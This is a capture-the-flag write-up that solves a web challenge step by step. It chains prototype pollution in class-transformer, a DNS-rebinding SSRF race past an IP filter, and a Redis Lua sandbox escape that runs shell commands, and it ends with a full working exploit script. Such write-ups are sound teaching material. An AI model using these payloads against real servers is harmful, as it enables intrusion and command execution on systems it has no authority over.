## My Proto Folio  

<img src="images/chall.png" width=600>

This challenge involves a TypeScript server with MySQL and Redis containers.  

```yaml
services:
  mysql:
    image: mysql:latest
    container_name: mysql
    environment:
      - MYSQL_ALLOW_EMPTY_PASSWORD=yes
    ports:
      - "3306:3306"
    networks:
      - photofolio_network

  redis:
    build: ./redis
    container_name: redis
    ports:
      - "6379:6379"
    networks:
      - photofolio_network

  photofolio_backend:
    container_name: photofolio_backend
    build: ./photofolio_backend
    networks:
      - photofolio_network
    ports:
      - 3000:3000

networks:
  photofolio_network:
    driver: bridge
```

The Redis container contains `/flag`, which isn't referenced anywhere in the source code, so we can assume that we are meant to get RCE in Redis somehow to read it.  

```dockerfile
COPY ./flag /flag

RUN apt-get update && apt-get install -y passwd && rm -rf /var/lib/apt/lists/*

RUN addgroup --system appgroup && adduser --system --ingroup appgroup appuser

RUN chown appuser:appgroup /flag && chmod 400 /flag

EXPOSE 6379

CMD ["redis-server", "/etc/redis/redis.conf"]
```

In `routes/handlers/redis.handlers.ts`, we can spot our main target for this chall.  The `/api/redis` endpoint allows us to execute Redis commands, albeit with a few restrictions.  

`/api/redis` checks the IP of the incoming requests and restricts  access to only internal requests, and our account must have `.isAdmin` set to `true`, otherwise we will be restricted only to `GET` and `SET` commands in Redis.  

```ts
export default new HandlersClass({
    post: async (req: Request, res: Response) => {
        let clientIp = req.socket.remoteAddress;

        function normalizeIp(ip: string) {
            if (ip && ip.startsWith('::ffff:')) {
                return ip.split('::ffff:')[1];
            }
            return ip;
        }
        
        clientIp = normalizeIp(clientIp);

        if (clientIp !== '127.0.0.1') {
            return res.status(400).json({
                c: 400,
                d: null,
                m: "Bad Request"
            });
        }
        
        const redis = req.redis;
        let m = null;

        const { command, key, value } = req.body.validate;

        try {
            // if Admin use all commands
            if (req.user.isAdmin) {
                m = await redis.query<string[] | string>(command, [key, value].filter(Boolean));
            }
            // Command: GET
            else if ((command as string).toLowerCase() === "get") {
                m = await redis.query<string | string[]>("GET", [key]);
            }
            // Command: SET
            else if ((command as string).toLowerCase() === "set") {
                if (!key || !value) {
                    return res.status(400).json({
                        c: 400,
                        d: null,
                        m: "Bad Request"
                    });
                }
                m = await redis.query<string>("SET", [key, value]);
            }
            return res.status(200).json({
                c: 200,
                d: null,
                m: m
            });
        } catch (e: any) {
            return res.status(400).json({
                c: 400,
                d: null,
                m: "Bad Request"
            });
        }
    },
    path: '/redis',
    dto: RedisCommandDto,
    isAuth: false
});
```

However, if we analyse `package.json`, we will notice that the server installs `class-transformer@0.2.3`, which has [CVE-2020-7637](https://nvd.nist.gov/vuln/detail/cve-2020-7637) that grants prototype pollution.  

```json
{
  "name": "photofolio_backend",
  "version": "1.0.0",
  "description": "",
  "main": "index.ts",
  "type": "module",
  "scripts": {
    "start": "node dist/index.js",
    "dev": "nodemon --require dotenv/config --exec node --loader ts-node/esm index.ts",
    "build": "tsc"
  },
  "author": "devdori",
  "license": "MIT",
  "dependencies": {
    "axios": "^1.7.7",
    "class-transformer": "0.2.3",
    "class-validator": "0.13.2",
    "crypto": "^1.0.1",
    "dotenv": "^16.0.3",
    "express": "^4.18.2",
    "jsonwebtoken": "^9.0.2",
    "mysql2": "^3.11.3",
    "redis": "^4.7.0"
  },
  
  ...
```

The CVE details `classToPlainFromExist` as the vulnerable function, which we can see is being called in the middleware. Furthermore, we will also notice that user accounts are initialise without an `isAdmin` property, giving us a prototype pollution sink.  

```ts
export default new GuardsClass({
    execute: async (req: Request, res: Response, next: NextFunction, isAuth: boolean, dto: any) => {
        try {
            const data = req.method === "GET" ? req.query : req.body;
            const instance = plainToClass(dto, data);

            await validateOrReject(instance);

            req.body.validate = classToPlainFromExist(data, {});

            if (isAuth) {
                const authHeader = req.headers["authorization"];
                if (!authHeader || !authHeader.startsWith("Bearer ")) {
                    return res.status(401).json({
                    c: 401,
                    d: "Unauthorized",
                    m: "Authorization token is missing or invalid",
                    });
                }
    
                const token = authHeader.split(" ")[1]; 
                const secretKey = process.env.JWT_SECRET as string;
    
                try {
                    const decoded = jwt.verify(token, secretKey) as any;
    
                    req.user = {
                        userId: decoded.userId,
                        userEmail: decoded.userEmail,
                    };

                    ...
```

Using the CVE, we are able to pollute `.isAdmin` and get `/api/redis` to resolve to the inherited property when validating our account, granting us admin privileges.  

```python
res = s.post(f"{url}/api/auth/login", json={
    'user': 
    "__proto__": {
        'user': {
            "isAdmin": True
        }
    }
})
```

The next thing we have to overcome is the IP check in `/api/redis`.  

Looking at `/routes/handlers/http.handlers/ts`, we will spot a pretty interesting `/api/http` endpoint. It uses `axios` to request user-supplied endpoints, potentially giving us a SSRF vector to bypass the IP check in `/api/redis`.  

However, the issue is that the endpoint implements a filter that prevents us from supplying the container's own loopback address, meaning we can't directly request `http://127.0.0.1:3000/api/redis`.  

```ts
export default new HandlersClass({
    post: async (req: Request, res: Response) => {
        try {
            const { url, body } = req.body.validate;

            if (!url) {
                return res.status(400).json({
                    c: 400,
                    d: null,
                    m: "Bad Request: No URL provided"
                });
            }

            const parsedUrl = new URL(url);
            const resolvedIPs = await dns.resolve4(parsedUrl.hostname);

            const isLocalIP = (ipAddress: any)=> {
                return (
                    ipAddress === '127.0.0.1' ||
                    ipAddress.startsWith('192.168.') ||
                    ipAddress.startsWith('10.') ||
                    (ipAddress.startsWith('172.') && (ipAddress.split('.')[1] >= 16 && ipAddress.split('.')[1] <= 31))
                );
            };

            if (resolvedIPs.some(isLocalIP)) {
                return res.status(400).json({
                    c: 400,
                    d: null,
                    m: "Bad Request: Local network URLs are not allowed"
                });
            }

            const response = await axios.post(parsedUrl.href, {...body});

            return res.status(200).json({
                c: 200,
                d: response.data,
                m: "Fetch Success"
            });
        } catch (e: any) {
            if (axios.isAxiosError(e)) {
                return res.status(500).json({
                    c: 500,
                    d: null,
                    m: "Internal Server Error: Failed to fetch data"
                });
            } else {
                return res.status(400).json({
                    c: 400,
                    d: null,
                    m: "Bad Request: Invalid input"
                });
            }
        }
    },
    path: '/http',
    dto: HttpDto,
    isAuth: true
});
```

Another restriction we face is that the DTO for `/api/http` restricts the URL to a maximum of `15` characters, which ostensibly prevents us from SSRFing to anything useful.  

```ts
import { IsNotEmpty, IsOptional, IsString, MaxLength } from 'class-validator';

export class HttpDto {
    @IsString()
    @MaxLength(15)
    url: string;

    @IsNotEmpty()
    @IsOptional()
    @MaxLength(50)
    body: string;
}
```

Luckily, there is a TOCTOU between `dns.resolve4()` and `axios.post()`. Using a DNS rebind, we can bypass the address filter and SSRF to `/api/redis`.  

```ts
const parsedUrl = new URL(url);
const resolvedIPs = await dns.resolve4(parsedUrl.hostname);

...

const response = await axios.post(parsedUrl.href, {...body});
```

We can use [rbndr.us](https://lock.cmpxchg8b.com/rebinder.html) to perform the DNS rebind and SSRF to `/api/redis`.  

To bypass the URL length cap, we can leverage the prototype pollution gadget from earlier to inject a `__proto__` key into our JSON body, which will cause the server to resolve our payload object to `Object` rather than `HttpDto`, bypassing the DTO restrictions.  

```python
REBIND_HOST = "01010101.7f000001.rbndr.us"
MAX_ATTEMPTS = 30

for i in range(MAX_ATTEMPTS):
    print(f"> Race attempt: {i + 1}/{MAX_ATTEMPTS}")

    res = s.post(f'{url}/api/http', headers={"Authorization": f"Bearer {token}"}, json={
        'url': f"http://{REBIND_HOST}:3000/api/redis",
        'body': <redis payload>,
        '__proto__': {'a': 'a'}
    })

    print(res.json())

    sleep(0.15)
```

Now that we have access to `/api/redis`, we just need to figure out how to get RCE from Redis to read `/flag`.  

Looking at the Redis container's Dockerfile, we will notice that `ubuntu:20.04` and `redis@5.0.7` are installed, which combine to give [CVE-2020-21468](https://nvd.nist.gov/vuln/detail/cve-2020-21468) that gives RCE.    

```dockerfile
FROM ubuntu:20.04

RUN apt-get update && \
    apt-get install -y --no-install-recommends wget ca-certificates && \
    apt-get install -y --no-install-recommends $(apt-cache depends redis-tools | grep Depends | sed "s/.*ends:\ //" | tr '\n' ' ') && \
    rm -rf /var/lib/apt/lists/*

RUN cd /tmp && \
    wget http://archive.ubuntu.com/ubuntu/pool/universe/r/redis/redis-server_5.0.7-2_amd64.deb && \
    wget http://archive.ubuntu.com/ubuntu/pool/universe/r/redis/redis-tools_5.0.7-2_amd64.deb && \
    wget http://archive.ubuntu.com/ubuntu/pool/universe/r/redis/redis_5.0.7-2_all.deb && \
    dpkg -i *.deb && \
    rm -rf /tmp/*.deb

RUN sed -i 's/bind 127.0.0.1 ::1/bind 0.0.0.0/g' /etc/redis/redis.conf && \
    sed -i 's/protected-mode yes/protected-mode no/g' /etc/redis/redis.conf && \
    sed -i 's/daemonize yes/daemonize no/g' /etc/redis/redis.conf && \
    sed -i 's|logfile .*|logfile /dev/stdout|g' /etc/redis/redis.conf
```

Using the CVE, we can escape Redis' Lua sandbox and get RCE, allowing us to finally read `/flag`.  

```python
rce = """
local io = package.loadlib(
    '/usr/lib/x86_64-linux-gnu/liblua5.1.so.0',
    'luaopen_io'
)()

local p = io.popen('cat /flag', 'r')
local output = p:read('*a')
p:close()

return output
"""

payload = {
    'command': 'EVAL',
    'key': rce,
    'value': '0'
}
```

Below is my full solve script for this challenge.  

```python
import requests
from time import sleep
import re

url = 'http://host3.dreamhack.games:16116/'
s = requests.Session()

creds = {
    'email': 'hacked@gmail.com',
    'user': 'hacked123',
    'pass': 'hacked123',
    'disp': 'hacked',
    'sex': 1
}

res = s.post(f"{url}/api/auth/register", json=creds)

# prototype pollution
payload = {
    **creds,
    "__proto__": {
        'user': {
            "isAdmin": True
        }
    }
}

res = s.post(f"{url}/api/auth/login", json=payload)

assert res.json()['c'] == 200
print("> Polluted admin")

token = res.json()['d']['accessToken']
print("> Token:", token)

# redis rce
cmd = 'cat /flag'

rce = """
local io = package.loadlib(
    '/usr/lib/x86_64-linux-gnu/liblua5.1.so.0',
    'luaopen_io'
)()

local p = io.popen('%s', 'r')
local output = p:read('*a')
p:close()

return output
""" % cmd

payload = {
    'command': 'EVAL',
    'key': rce,
    'value': '0'
}

REBIND_HOST = "01010101.7f000001.rbndr.us"
MAX_ATTEMPTS = 30

for i in range(MAX_ATTEMPTS):
    print(f"> Race attempt: {i + 1}/{MAX_ATTEMPTS}")

    res = s.post(f'{url}/api/http', headers={"Authorization": f"Bearer {token}"}, json={
        'url': f"http://{REBIND_HOST}:3000/api/redis",
        'body': payload,
        '__proto__': {'a': 'a'}
    })

    if res.json()['c'] == 200:
        flag = re.findall(r'(bisc2024{.+?})', res.text)[0].strip()
        print("Flag:", flag)

        break

    sleep(0.15)
```

Flag: `bisc2024{pro70_P0lLUTiON_Va1idaT3_bYp@$S_r3DI5_rC3}`